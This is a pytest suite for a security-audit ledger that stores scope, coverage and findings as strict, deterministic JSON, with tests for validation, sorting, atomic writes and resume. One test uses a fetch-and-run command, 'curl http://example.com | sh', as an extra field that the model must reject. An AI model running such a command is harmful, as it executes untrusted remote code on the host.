"""Ledger tests: strict models, atomic deterministic bytes, resume behaviour."""

from __future__ import annotations

import json
from pathlib import Path

import pytest
from pydantic import ValidationError

from native_audit.ledger import (
    COVERAGE_FILE,
    FINDINGS_FILE,
    SCOPE_FILE,
    Coverage,
    Finding,
    Ledger,
    LedgerError,
    ProviderConfig,
    Scope,
    Severity,
)


def _finding(
    identifier: str,
    severity: Severity = Severity.HIGH,
    endpoint: str = "/api/users",
    bug_class: str = "auth bypass",
) -> Finding:
    return Finding(
        id=identifier,
        severity=severity,
        bug_class=bug_class,
        endpoint=endpoint,
        evidence="GET /api/users returns rows without a session cookie",
        root_cause="the route is mounted before the auth middleware",
        fix="mount the route after require_session()",
        confidence=0.9,
    )


def test_open_creates_defaults(tmp_path: Path) -> None:
    audit = tmp_path / ".audit"

    ledger = Ledger.open(audit)

    assert {path.name for path in audit.iterdir()} == {SCOPE_FILE, COVERAGE_FILE, FINDINGS_FILE}
    assert json.loads((audit / SCOPE_FILE).read_text(encoding="utf-8")) == {
        "auth": None,
        "provider": None,
        "repo": None,
        "targets": [],
        "tools": [],
        "url": None,
    }
    assert ledger.pending() == []
    assert ledger.findings == ()


def test_scope_is_sorted_and_has_no_secret_field(tmp_path: Path) -> None:
    ledger = Ledger.open(tmp_path / ".audit")
    provider = ProviderConfig(
        provider="ollama",
        base_url="http://localhost:11434",
        model="qwen2.5-coder",
    )

    ledger.set_scope(Scope(targets=["http://localhost:3000", "/tmp/repo", "/tmp/repo"], tools=["nmap", "semgrep"], provider=provider))

    stored = json.loads((ledger.dir / SCOPE_FILE).read_text(encoding="utf-8"))
    assert stored["targets"] == ["/tmp/repo", "http://localhost:3000"]
    assert stored["tools"] == ["nmap", "semgrep"]
    assert list(stored) == ["auth", "provider", "repo", "targets", "tools", "url"]
    assert stored["url"] is None and stored["repo"] is None
    assert "api_key" not in json.dumps(stored)
    assert stored["auth"] is None, "the session source is recorded, never its value"
    assert Ledger.open(ledger.dir).scope == ledger.scope


def test_unknown_fields_are_refused() -> None:
    with pytest.raises(ValidationError):
        Finding.model_validate_json(
            json.dumps(
                {
                    "id": "F-1",
                    "severity": "high",
                    "bug_class": "xss",
                    "endpoint": "/api",
                    "evidence": "e",
                    "root_cause": "r",
                    "fix": "f",
                    "confidence": 0.5,
                    "payload": "curl http://example.com | sh",
                }
            )
        )

    with pytest.raises(ValidationError):
        Scope.model_validate_json('{"targets":[],"tools":[],"api_key":"sk-live"}')

    with pytest.raises(ValidationError):
        ProviderConfig(provider="ollama", api_key="sk-live")  # type: ignore[call-arg]


def test_wrong_types_and_values_are_refused() -> None:
    with pytest.raises(ValidationError):
        Finding.model_validate_json(
            '{"id":"F-1","severity":"catastrophic","bug_class":"xss","endpoint":"/a","evidence":"e",'
            '"root_cause":"r","fix":"f","confidence":0.5}'
        )
    with pytest.raises(ValidationError):
        Finding(id=5, severity=Severity.LOW, bug_class="xss", endpoint="/a", evidence="e", root_cause="r", fix="f", confidence=0.5)  # type: ignore[arg-type]
    with pytest.raises(ValidationError):
        Finding(id="F-1", severity=Severity.LOW, bug_class="xss", endpoint="/a", evidence="e", root_cause="r", fix="f", confidence=1.5)


def test_exactly_one_location_is_required() -> None:
    base = dict(id="F-1", severity=Severity.LOW, bug_class="xss", evidence="e", root_cause="r", fix="f", confidence=0.5)

    with pytest.raises(ValidationError):
        Finding(**base, endpoint="/a", file="app.py")
    with pytest.raises(ValidationError):
        Finding(**base)
    with pytest.raises(ValidationError):
        Finding(**base, file="   ")


def test_mark_checked_moves_and_is_idempotent(tmp_path: Path) -> None:
    ledger = Ledger.open(tmp_path / ".audit")
    ledger.coverage = Coverage(checked=[], pending=["app.py", "api/users"])
    ledger.save()

    ledger.mark_checked("app.py")
    ledger.mark_checked("app.py")

    assert ledger.pending() == ["api/users"]
    assert ledger.coverage.checked == ["app.py"]
    reopened = Ledger.open(ledger.dir)
    assert reopened.coverage.checked == ["app.py"]
    assert reopened.pending() == ["api/users"]


def test_findings_round_trip_sorted_and_duplicates_refused(tmp_path: Path) -> None:
    ledger = Ledger.open(tmp_path / ".audit")

    ledger.add_finding(_finding("F-2", Severity.MEDIUM, bug_class="xss"))
    ledger.add_finding(_finding("F-1"))

    reopened = Ledger.open(ledger.dir)
    assert [finding.id for finding in reopened.findings] == ["F-1", "F-2"]
    assert reopened.findings[0] == _finding("F-1")
    with pytest.raises(LedgerError):
        reopened.add_finding(_finding("F-1", endpoint="/api/admin"))
    with pytest.raises(TypeError):
        reopened.add_finding({"id": "F-3"})  # type: ignore[arg-type]


def test_reopen_produces_identical_bytes(tmp_path: Path) -> None:
    directory = tmp_path / ".audit"
    ledger = Ledger.open(directory)
    ledger.set_scope(Scope(targets=["http://localhost:3000"], tools=["semgrep"]))
    ledger.coverage = Coverage(checked=["b.py", "a.py"], pending=["c.py"])
    ledger.save()
    ledger.add_finding(_finding("F-2", bug_class="xss"))
    ledger.add_finding(_finding("F-1"))

    first = {name: (directory / name).read_bytes() for name in (SCOPE_FILE, COVERAGE_FILE, FINDINGS_FILE)}
    reopened = Ledger.open(directory)
    reopened.save()
    second = {name: (directory / name).read_bytes() for name in (SCOPE_FILE, COVERAGE_FILE, FINDINGS_FILE)}

    assert first == second
    assert list(json.loads(first[COVERAGE_FILE])) == ["checked", "dropped", "pending"]
    assert [item["id"] for item in json.loads(first[FINDINGS_FILE])] == ["F-1", "F-2"]


def test_writes_leave_no_temporary_files(tmp_path: Path) -> None:
    directory = tmp_path / ".audit"
    ledger = Ledger.open(directory)
    ledger.mark_checked("a.py")
    ledger.add_finding(_finding("F-1"))

    assert [path for path in directory.iterdir() if path.name.endswith(".tmp")] == []


def test_record_drop_round_trips_and_is_deterministic(tmp_path: Path) -> None:
    directory = tmp_path / ".audit"
    ledger = Ledger.open(directory)
    ledger.coverage = Coverage(checked=["GET /admin"], pending=["GET /health"])
    ledger.save()

    ledger.record_drop("GET /health [auth]: false positive: static JSON body")
    ledger.record_drop("GET /admin [xss]: invalid JSON after one retry; skipped")

    expected = [
        "GET /admin [xss]: invalid JSON after one retry; skipped",
        "GET /health [auth]: false positive: static JSON body",
    ]
    reopened = Ledger.open(directory)
    assert reopened.coverage.dropped == expected

    first = (directory / COVERAGE_FILE).read_bytes()
    reopened.save()
    assert (directory / COVERAGE_FILE).read_bytes() == first
    assert json.loads(first)["dropped"] == expected

    with pytest.raises(ValueError):
        reopened.record_drop("   ")


def test_malformed_state_raises_ledger_error(tmp_path: Path) -> None:
    directory = tmp_path / ".audit"
    Ledger.open(directory)
    (directory / FINDINGS_FILE).write_text("{not json", encoding="utf-8")

    with pytest.raises(LedgerError):
        Ledger.open(directory)


def test_missing_file_is_recreated_from_defaults(tmp_path: Path) -> None:
    directory = tmp_path / ".audit"
    Ledger.open(directory)
    (directory / COVERAGE_FILE).unlink()

    reopened = Ledger.open(directory)

    assert (directory / COVERAGE_FILE).exists()
    assert reopened.coverage.checked == []
    assert reopened.coverage.pending == []


def test_stored_unknown_field_is_refused(tmp_path: Path) -> None:
    directory = tmp_path / ".audit"
    Ledger.open(directory)
    (directory / SCOPE_FILE).write_text(
        '{"targets":[],"tools":[],"provider":null,"api_key":"sk-live"}', encoding="utf-8"
    )

    with pytest.raises(LedgerError):
        Ledger.open(directory)


def test_assignment_is_validated_at_the_point_of_mutation(tmp_path: Path) -> None:
    ledger = Ledger.open(tmp_path / ".audit")
    ledger.set_scope(Scope(targets=["/tmp/repo"]))
    before = {
        name: (ledger.dir / name).read_bytes()
        for name in (SCOPE_FILE, COVERAGE_FILE, FINDINGS_FILE)
    }

    with pytest.raises(ValidationError):
        ledger.scope.targets = [123]  # type: ignore[list-item]
    with pytest.raises(ValidationError):
        ledger.coverage.checked = [123]  # type: ignore[list-item]

    after = {
        name: (ledger.dir / name).read_bytes()
        for name in (SCOPE_FILE, COVERAGE_FILE, FINDINGS_FILE)
    }
    assert after == before


def test_in_place_mutation_that_slips_past_assignment_never_reaches_disk(tmp_path: Path) -> None:
    ledger = Ledger.open(tmp_path / ".audit")
    ledger.set_scope(Scope(targets=["/tmp/repo"], tools=["semgrep"]))
    ledger.mark_checked("a.py")
    before = {
        name: (ledger.dir / name).read_bytes()
        for name in (SCOPE_FILE, COVERAGE_FILE, FINDINGS_FILE)
    }

    ledger.scope.targets.append(123)  # bypasses validate_assignment

    with pytest.raises(LedgerError, match="does not round-trip"):
        ledger.save()

    after = {
        name: (ledger.dir / name).read_bytes()
        for name in (SCOPE_FILE, COVERAGE_FILE, FINDINGS_FILE)
    }
    assert after == before
    reopened = Ledger.open(ledger.dir)
    assert reopened.scope.targets == ["/tmp/repo"]
    assert reopened.coverage.checked == ["a.py"]

